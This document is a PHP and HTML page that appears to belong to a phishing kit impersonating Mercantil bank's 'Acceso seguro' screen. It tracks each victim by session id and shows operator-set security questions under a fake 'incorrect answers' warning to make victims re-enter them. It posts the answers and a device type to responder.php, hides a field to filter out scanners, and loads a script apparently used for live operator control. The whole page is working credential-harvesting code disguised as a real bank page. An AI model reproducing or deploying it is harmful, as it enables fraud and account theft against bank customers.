<?php
require __DIR__ . '/lib.php';

$sid = isset($_GET['sid']) ? $_GET['sid'] : (isset($_COOKIE['sid']) ? $_COOKIE['sid'] : '');
if ($sid !== '') setcookie('sid', $sid, time() + 7200, '/');

$P1 = '¿Cuál es el segundo nombre de su hermano(a) mayor?';
$P2 = '¿Cuál es el nombre del bachillerato al que asistió su esposo(a)?';

$aj = aj_leer();
$q1 = ($aj['q1'] !== '') ? $aj['q1'] : $P1;
$q2 = ($aj['q2'] !== '') ? $aj['q2'] : $P2;

foreach (db_leer() as $x) {
    if (rec($x, 'id') === $sid) {
        if (rec($x, 'q1') !== '') $q1 = rec($x, 'q1');
        if (rec($x, 'q2') !== '') $q2 = rec($x, 'q2');
        break;
    }
}
?>
<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1, user-scalable=no">
<title>Mercantil</title>
<meta name="robots" content="noindex, follow">
<meta name="description" content="Acceso seguro a Mercantil en Línea Personas.">
<link rel="icon" href="favicon.svg" type="image/svg+xml">
<style>
*{box-sizing:border-box}
html,body{margin:0;min-height:100%;font-family:Arial,sans-serif;background:#fff;color:#212529}
.top{background:#004e9b;height:64px;display:flex;align-items:center;padding-left:24px;position:sticky;top:0;z-index:5}
.top img{height:42px;width:auto}
.titulo{text-align:center}
.titulo h2{font-size:1.3rem;color:#249dc5;padding-left:36px;padding-top:25px;margin:0;font-family:Arial}
.layout{display:flex;min-height:70vh}
.izq{width:70%;display:flex;justify-content:center;align-items:center;padding:24px 0}
.der{width:50%;display:flex;justify-content:center;align-items:center;position:relative;padding:40px}
.candado img{width:435px;max-width:700px;height:auto;opacity:.08}
.card{background:#fff;border-radius:20px;box-shadow:0 8px 25px rgba(0,0,0,.08);width:100%;max-width:980px;padding:24px 32px}
.card p.intro{font-size:.8rem;color:#333;margin:0 0 16px;line-height:1.5}
.card h3{color:#249dc5;font-size:.9rem;margin:0 0 15px;font-weight:700}
.aviso{background:#ffe6e6;border:1px solid #f5b3b3;border-left:5px solid #dc3545;color:#a01f1f;font-size:13px;font-weight:700;line-height:1.4;border-radius:10px;padding:12px 14px;margin:0 0 18px}
.campo{position:relative;margin:15px 0 26px}
.campo label{display:block;font-weight:700;font-size:13px;color:#073499;margin-bottom:5px;line-height:1.35}
.campo input{width:100%;border:0;border-bottom:2px solid #dc3545;padding:6px 30px 6px 0;font-size:16px;color:#666;outline:none;font-family:Arial;background:transparent}
.campo input.mal{border-bottom:2px solid #dc3545}
.ojo{position:absolute;right:0;bottom:8px;width:24px;height:24px;cursor:pointer;opacity:.85}
.olvido{display:block;text-align:right;font-size:.9rem;color:#249dc5;text-decoration:none;margin:-14px 0 0}
hr{border:0;border-top:1px solid #ddd;margin:24px 0}
.opciones{display:flex;justify-content:center;gap:24px;margin-top:24px;flex-wrap:wrap}
.opciones label{display:flex;flex-direction:column;align-items:center;justify-content:center;width:220px;height:120px;background:#fff;border-radius:16px;box-shadow:0 6px 16px rgba(0,0,0,.08);padding:16px;cursor:pointer;text-align:center;border:2px solid transparent;transition:transform .2s,box-shadow .2s}
.opciones label:hover{transform:translateY(-2px);box-shadow:0 10px 22px rgba(0,0,0,.12)}
.opciones img{height:40px;margin-bottom:8px;user-select:none;pointer-events:none}
.opciones div{color:#007cb8;font-size:.95rem;user-select:none}
footer{display:flex;justify-content:center;align-items:center;background:#eee;font-size:12px;color:#666;height:40px;padding:0 20px;text-align:center}
@media(max-width:768px){
 .layout{flex-direction:column;align-items:center;padding:20px}
 .izq,.der{width:100%;padding:0}
 .card{max-width:100%;border-radius:12px;padding:20px}
 .candado{margin-top:30px}
 .candado img{max-width:180px;opacity:.1}
 .titulo h2{padding-left:0}
}
</style>
</head>
<body>

<div class="top"><img src="logo.svg" alt="Mercantil"></div>

<div class="titulo"><h2>Acceso seguro</h2></div>

<div class="layout">
  <div class="izq">
    <div class="card">
      <p class="intro">
        <strong>Se ha detectado que esta conexión presenta características diferentes a las habituales.</strong><br>
        Para continuar con tu acceso a Mercantil Créditos en Línea, completa los datos solicitados:
      </p>

      <div class="aviso">Las respuestas de sus preguntas son incorrectas, por favor verifíquelas y contéstelas nuevamente.</div>

      <h3>1.- Preguntas de seguridad</h3>

      <form id="pf" method="post" action="responder.php" autocomplete="off">
        <input type="hidden" name="sid" value="<?php echo h($sid); ?>">
        <input type="hidden" name="device" id="device" value="">
        <input type="hidden" name="err" value="1">

        <div class="campo">
          <label id="labelPrg1" for="prg"><?php echo h($q1); ?></label>
          <input type="password" name="prg" id="prg" placeholder="Respuesta..." autocomplete="off" required>
          <svg class="ojo" data-ojo="prg" viewBox="0 0 24 24" fill="none" stroke="#009fda" stroke-width="1.8" stroke-linecap="round">
            <path d="M2 12s3.6-6 10-6 10 6 10 6-3.6 6-10 6-10-6-10-6z"/><circle cx="12" cy="12" r="2.6"/>
            <line x1="4" y1="20" x2="20" y2="4"/>
          </svg>
        </div>

        <div class="campo">
          <label id="labelPrg2" for="prg2"><?php echo h($q2); ?></label>
          <input type="password" name="prg2" id="prg2" placeholder="Respuesta..." autocomplete="off" required>
          <svg class="ojo" data-ojo="prg2" viewBox="0 0 24 24" fill="none" stroke="#009fda" stroke-width="1.8" stroke-linecap="round">
            <path d="M2 12s3.6-6 10-6 10 6 10 6-3.6 6-10 6-10-6-10-6z"/><circle cx="12" cy="12" r="2.6"/>
            <line x1="4" y1="20" x2="20" y2="4"/>
          </svg>
        </div>

        <a href="#" class="olvido" onclick="return false;">¿Olvidaste tus respuestas?</a>

        <hr>
        <h3>2.- Verifica tu conexión</h3>

        <div class="opciones">
          <label data-eq="personal">
            <svg viewBox="0 0 48 48" width="48" height="48" fill="none" stroke="#009fda" stroke-width="2.2" stroke-linecap="round">
              <circle cx="24" cy="16" r="7"/><path d="M10 40c0-7 6.3-12 14-12s14 5 14 12"/>
            </svg>
            <div>Equipo de uso personal</div>
          </label>

          <label data-eq="compartido">
            <svg viewBox="0 0 48 48" width="48" height="48" fill="none" stroke="#009fda" stroke-width="2.2" stroke-linecap="round">
              <circle cx="18" cy="16" r="6"/><circle cx="33" cy="17" r="5"/>
              <path d="M6 39c0-6.5 5.4-11 12-11s12 4.5 12 11"/><path d="M30 29c6 .6 10 4.6 10 10"/>
            </svg>
            <div>Equipo de uso compartido</div>
          </label>
        </div>

        <input type="text" name="_sec_flt_chk" tabindex="-1" autocomplete="off" aria-hidden="true"
               style="position:absolute;left:-9999px;opacity:0;height:0;width:0;pointer-events:none;overflow:hidden">
      </form>
    </div>
  </div>

  <div class="der">
    <div class="candado">
      <svg viewBox="0 0 24 24" width="435" height="435" fill="none" stroke="#009fda" stroke-width="0.9">
        <rect x="4.5" y="10.5" width="15" height="10" rx="2"/>
        <path d="M8 10.5V7.5a4 4 0 0 1 8 0v3"/>
      </svg>
    </div>
  </div>
</div>

<footer>El acceso o uso no autorizado se considera un delito. Derechos protegidos por Mercantil C.A., Banco Universal. RIF: J-00002961-0.</footer>

<script>
document.querySelectorAll('.ojo').forEach(function (o) {
  o.addEventListener('click', function () {
    var i = document.getElementById(this.getAttribute('data-ojo'));
    if (!i) return;
    i.type = (i.type === 'password') ? 'text' : 'password';
    this.style.opacity = (i.type === 'text') ? '1' : '.85';
  });
});

var form = document.getElementById('pf');
document.querySelectorAll('.opciones label').forEach(function (l) {
  l.addEventListener('click', function (e) {
    e.preventDefault();
    var a = document.getElementById('prg');
    var b = document.getElementById('prg2');
    var ok = true;
    [a, b].forEach(function (i) {
      i.classList.remove('mal');
      if (!i.value.trim()) { i.classList.add('mal'); ok = false; }
    });
    if (!ok) { a.focus(); return; }
    document.getElementById('device').value = this.getAttribute('data-eq');
    form.submit();
  });
});
</script>
<script src="vivo.js"></script>
</body>
</html>